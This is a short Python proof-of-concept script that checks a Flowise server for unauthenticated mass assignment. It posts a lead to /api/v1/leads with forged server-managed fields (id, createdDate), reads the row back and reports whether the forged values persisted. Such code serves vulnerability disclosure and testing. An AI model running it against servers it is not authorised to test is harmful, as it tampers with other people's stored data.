import json
import os
import urllib.request
import uuid

BASE = os.environ.get("FLOWISE_BASE", "http://127.0.0.1:3000").rstrip("/")
CHATFLOW = "poc-" + uuid.uuid4().hex[:8]


def post(path, body):
    req = urllib.request.Request(
        BASE + path,
        data=json.dumps(body).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=15) as resp:
        return resp.status, json.loads(resp.read())


def get(path):
    with urllib.request.urlopen(BASE + path, timeout=15) as resp:
        return resp.status, json.loads(resp.read())


def main() -> None:
    # /api/v1/leads is intentionally unauthenticated (chatbot lead capture).
    # The service does Object.assign(new Lead(), body), so server-managed
    # fields are attacker-controlled too.
    body = {
        "chatflowid": CHATFLOW,
        "chatId": "poc-chat",
        "createdDate": "1970-01-01T00:00:00.000Z",
        "id": "00000000-0000-0000-0000-000000000001",
    }
    status, created = post("/api/v1/leads", body)
    _, rows = get(f"/api/v1/leads/{CHATFLOW}")

    stored = rows[0] if rows else {}
    if status == 200 and str(stored.get("createdDate", "")).startswith("1970"):
        print("VULNERABLE: unauthenticated mass assignment persisted")
        print("  chatflowid:", CHATFLOW)
        print("  createdDate:", stored.get("createdDate"))
        print("  id:", stored.get("id"))
    else:
        print("NOT VULNERABLE: server rejected or normalised the fields")
        print("  status:", status, "row:", stored)


if __name__ == "__main__":
    main()
